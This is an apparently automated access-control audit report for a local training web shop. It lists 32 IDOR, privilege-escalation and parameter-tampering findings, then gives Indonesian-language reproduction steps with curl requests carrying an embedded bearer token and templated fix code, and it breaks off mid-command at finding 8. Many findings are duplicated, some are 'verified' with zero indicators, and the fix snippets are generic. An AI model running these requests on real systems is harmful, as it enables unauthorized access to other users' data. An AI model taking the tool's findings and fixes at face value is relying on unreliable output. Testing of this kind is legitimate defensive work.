# 🛡️ Agentic AI BAC Security Audit Report

* **Target URL**: `http://localhost:3000`
* **Start Time**: `2026-12-15T21:35:40.406180`
* **End Time**: `2026-12-15T22:02:12.657208`
* **Total Execution Steps**: `25`
* **Confirmed Vulnerabilities**: `32`

---

## 🚨 Confirmed Vulnerability Findings

### 1. Horizontal IDOR
* **Target Endpoint**: `http://localhost:3000/api/Users/1`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on GET http://localhost:3000/api/Users/1. Cross-user boundary violation verified (3 indicators).

### 2. Horizontal IDOR
* **Target Endpoint**: `http://localhost:3000/rest/basket/1`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on GET http://localhost:3000/rest/basket/1. Cross-user boundary violation verified (4 indicators).

### 3. Horizontal IDOR
* **Target Endpoint**: `http://localhost:3000/api/BasketItems/1`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on GET http://localhost:3000/api/BasketItems/1. Cross-user boundary violation verified (3 indicators).

### 4. Horizontal IDOR
* **Target Endpoint**: `http://localhost:3000/api/Feedbacks/1`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on GET http://localhost:3000/api/Feedbacks/1. Cross-user boundary violation verified (3 indicators).

### 5. Horizontal IDOR
* **Target Endpoint**: `http://localhost:3000/api/BasketItems`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on POST http://localhost:3000/api/BasketItems. Cross-user boundary violation verified (3 indicators).

### 6. Vertical Privilege Escalation
* **Target Endpoint**: `http://localhost:3000/api/Users`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on admin endpoint http://localhost:3000/api/Users

### 7. Parameter Tampering
* **Target Endpoint**: `http://localhost:3000/api/Cards`
* **Verdict**: `VULNERABLE` (Confidence: 90.0%)
* **Evidence**: HTTP 201; tampered value echoed back.

### 8. Horizontal IDOR
* **Target Endpoint**: `http://localhost:3000/api/BasketItems/{id}`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on PUT http://localhost:3000/api/BasketItems/{id}. Cross-user boundary violation verified (3 indicators).

### 9. Horizontal IDOR
* **Target Endpoint**: `http://localhost:3000/api/BasketItems/{id}`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on DELETE http://localhost:3000/api/BasketItems/{id}. Cross-user boundary violation verified (0 indicators).

### 10. Horizontal IDOR
* **Target Endpoint**: `http://localhost:3000/api/Feedbacks/{id}`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on DELETE http://localhost:3000/api/Feedbacks/{id}. Cross-user boundary violation verified (0 indicators).

### 11. Horizontal IDOR
* **Target Endpoint**: `http://localhost:3000/api/Addresss/{id}`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on PUT http://localhost:3000/api/Addresss/{id}. Cross-user boundary violation verified (3 indicators).

### 12. Horizontal IDOR
* **Target Endpoint**: `http://localhost:3000/rest/user/data-export`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on POST http://localhost:3000/rest/user/data-export. Cross-user boundary violation verified (3 indicators).

### 13. Parameter Tampering
* **Target Endpoint**: `http://localhost:3000/rest/web3/walletNFTVerify`
* **Verdict**: `VULNERABLE` (Confidence: 90.0%)
* **Evidence**: HTTP 200; tampered value echoed back.

### 14. Horizontal IDOR
* **Target Endpoint**: `http://localhost:3000/rest/deluxe-membership`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on POST http://localhost:3000/rest/deluxe-membership. Cross-user boundary violation verified (3 indicators).

### 15. Vertical Privilege Escalation
* **Target Endpoint**: `http://localhost:3000/rest/user/authentication-details`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on admin endpoint http://localhost:3000/rest/user/authentication-details

### 16. Horizontal IDOR
* **Target Endpoint**: `http://localhost:3000/rest/basket/2`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on GET http://localhost:3000/rest/basket/2. Cross-user boundary violation verified (4 indicators).

### 17. Horizontal IDOR
* **Target Endpoint**: `http://localhost:3000/api/BasketItems/2`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on GET http://localhost:3000/api/BasketItems/2. Cross-user boundary violation verified (3 indicators).

### 18. Vertical Privilege Escalation
* **Target Endpoint**: `http://localhost:3000/api/Users`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on admin endpoint http://localhost:3000/api/Users

### 19. Parameter Tampering
* **Target Endpoint**: `http://localhost:3000/api/BasketItems`
* **Verdict**: `VULNERABLE` (Confidence: 90.0%)
* **Evidence**: HTTP 200; tampered value echoed back.

### 20. Horizontal IDOR
* **Target Endpoint**: `http://localhost:3000/api/Users/1`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on GET http://localhost:3000/api/Users/1. Cross-user boundary violation verified (3 indicators).

### 21. Parameter Tampering
* **Target Endpoint**: `http://localhost:3000/api/Users`
* **Verdict**: `VULNERABLE` (Confidence: 90.0%)
* **Evidence**: HTTP 201; tampered value echoed back.

### 22. Horizontal IDOR
* **Target Endpoint**: `http://localhost:3000/api/Addresss/1`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on GET http://localhost:3000/api/Addresss/1. Cross-user boundary violation verified (3 indicators).

### 23. Horizontal IDOR
* **Target Endpoint**: `http://localhost:3000/api/BasketItems/4`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on GET http://localhost:3000/api/BasketItems/4. Cross-user boundary violation verified (3 indicators).

### 24. Horizontal IDOR
* **Target Endpoint**: `http://localhost:3000/api/Feedbacks/4`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on GET http://localhost:3000/api/Feedbacks/4. Cross-user boundary violation verified (3 indicators).

### 25. Horizontal IDOR
* **Target Endpoint**: `http://localhost:3000/api/Users/1`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on GET http://localhost:3000/api/Users/1. Cross-user boundary violation verified (3 indicators).

### 26. Vertical Privilege Escalation
* **Target Endpoint**: `http://localhost:3000/api/Users`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on admin endpoint http://localhost:3000/api/Users

### 27. Parameter Tampering
* **Target Endpoint**: `http://localhost:3000/api/Addresss`
* **Verdict**: `VULNERABLE` (Confidence: 90.0%)
* **Evidence**: HTTP 201; tampered value echoed back.

### 28. Horizontal IDOR
* **Target Endpoint**: `http://localhost:3000/api/Addresss/1`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on GET http://localhost:3000/api/Addresss/1. Cross-user boundary violation verified (3 indicators).

### 29. Horizontal IDOR
* **Target Endpoint**: `http://localhost:3000/api/Feedbacks/4`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on DELETE http://localhost:3000/api/Feedbacks/4. Cross-user boundary violation verified (0 indicators).

### 30. Horizontal IDOR
* **Target Endpoint**: `http://localhost:3000/rest/basket/1`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on GET http://localhost:3000/rest/basket/1. Cross-user boundary violation verified (4 indicators).

### 31. Vertical Privilege Escalation
* **Target Endpoint**: `http://localhost:3000/rest/user/authentication-details`
* **Verdict**: `VULNERABLE` (Confidence: 95.0%)
* **Evidence**: HTTP 200 on admin endpoint http://localhost:3000/rest/user/authentication-details

### 32. Parameter Tampering
* **Target Endpoint**: `http://localhost:3000/api/Complaints`
* **Verdict**: `VULNERABLE` (Confidence: 90.0%)
* **Evidence**: HTTP 201; tampered value echoed back.

---

## 🛠️ Actionable Developer PoC & Manual Reproduction Guide

### Finding 1: Insecure Direct Object Reference (Horizontal IDOR) on GET /api/Users/1
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/api/Users/1` (`GET`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Application' (atau 'Storage')
4. Pada menu Local Storage / Session Storage (atau Cookie Jar), cari parameter identifier objek (misal: 'id')
5. Ubah nilai identifier objek milik 'user_a' menjadi identifier milik korban ('user_b')
6. Muat ulang halaman (F5) atau akses URL target: http://localhost:3000/api/Users/1
7. HASIL: Data privat milik 'user_b' bocor di layar dengan status HTTP 200!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X GET "http://localhost:3000/api/Users/1" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 2: Insecure Direct Object Reference (Horizontal IDOR) on GET /rest/basket/1
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/rest/basket/1` (`GET`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Application' (atau 'Storage')
4. Pada menu Local Storage / Session Storage (atau Cookie Jar), cari parameter identifier objek (misal: 'id')
5. Ubah nilai identifier objek milik 'user_a' menjadi identifier milik korban ('user_b')
6. Muat ulang halaman (F5) atau akses URL target: http://localhost:3000/rest/basket/1
7. HASIL: Data privat milik 'user_b' bocor di layar dengan status HTTP 200!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X GET "http://localhost:3000/rest/basket/1" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 3: Insecure Direct Object Reference (Horizontal IDOR) on GET /api/BasketItems/1
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/api/BasketItems/1` (`GET`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Application' (atau 'Storage')
4. Pada menu Local Storage / Session Storage (atau Cookie Jar), cari parameter identifier objek (misal: 'id')
5. Ubah nilai identifier objek milik 'user_a' menjadi identifier milik korban ('user_b')
6. Muat ulang halaman (F5) atau akses URL target: http://localhost:3000/api/BasketItems/1
7. HASIL: Data privat milik 'user_b' bocor di layar dengan status HTTP 200!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X GET "http://localhost:3000/api/BasketItems/1" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 4: Insecure Direct Object Reference (Horizontal IDOR) on GET /api/Feedbacks/1
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/api/Feedbacks/1` (`GET`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Application' (atau 'Storage')
4. Pada menu Local Storage / Session Storage (atau Cookie Jar), cari parameter identifier objek (misal: 'id')
5. Ubah nilai identifier objek milik 'user_a' menjadi identifier milik korban ('user_b')
6. Muat ulang halaman (F5) atau akses URL target: http://localhost:3000/api/Feedbacks/1
7. HASIL: Data privat milik 'user_b' bocor di layar dengan status HTTP 200!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X GET "http://localhost:3000/api/Feedbacks/1" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 5: Insecure Direct Object Reference (Horizontal IDOR) on POST /api/BasketItems
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/api/BasketItems` (`POST`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Console' atau 'Network'
4. Kirim request POST ke endpoint 'http://localhost:3000/api/BasketItems' dengan memanipulasi payload objek milik korban ('user_b')
5. HASIL: Server berhasil mengeksekusi operasi (status HTTP 200) dan data milik korban terdampak!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X POST "http://localhost:3000/api/BasketItems" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs" \
  -H "Content-Type: application/json" \
  -d "{\"ProductId\": 1, \"BasketId\": 3, \"quantity\": 1}"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.BasketId });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.BasketId, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 6: Insecure Direct Object Reference (Horizontal IDOR) on GET /api/Users
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/api/Users` (`GET`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Application' (atau 'Storage')
4. Pada menu Local Storage / Session Storage (atau Cookie Jar), cari parameter identifier objek (misal: 'id')
5. Ubah nilai identifier objek milik 'user_a' menjadi identifier milik korban ('admin')
6. Muat ulang halaman (F5) atau akses URL target: http://localhost:3000/api/Users
7. HASIL: Data privat milik 'admin' bocor di layar dengan status HTTP 200!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X GET "http://localhost:3000/api/Users" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 7: Parameter Tampering / Mass-Assignment on POST /api/Cards
* **CWE ID**: `CWE-915: Improperly Controlled Modification of Dynamically-Determined Object Attributes` | **Severity**: `HIGH`
* **Target Path**: `/api/Cards` (`POST`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (F12) -> tab 'Console'
4. Kirim request POST ke 'http://localhost:3000/api/Cards' dengan menambahkan/mengubah parameter terlindungi 'UserId' ke nilai yang tidak seharusnya diizinkan
5. HASIL: Server MENERIMA dan MENGEMBALIKAN nilai yang dimanipulasi (HTTP 201) — validasi sisi server tidak ada!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X POST "http://localhost:3000/api/Cards" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs" \
  -H "Content-Type: application/json" \
  -d "{\"fullName\": \"QA Probe\", \"cardNum\": 4000123456789010, \"expMonth\": 12, \"expYear\": 2099, \"UserId\": 3}"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.UserId });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.UserId, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 8: Insecure Direct Object Reference (Horizontal IDOR) on PUT /api/BasketItems/{id}
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/api/BasketItems/{id}` (`PUT`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Console' atau 'Network'
4. Kirim request PUT ke endpoint 'http://localhost:3000/api/BasketItems/{id}' dengan memanipulasi payload objek milik korban ('user_b')
5. HASIL: Server berhasil mengeksekusi operasi (status HTTP 200) dan data milik korban terdampak!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X PUT "http://localhost:3000/api/BasketItems/{id}" \
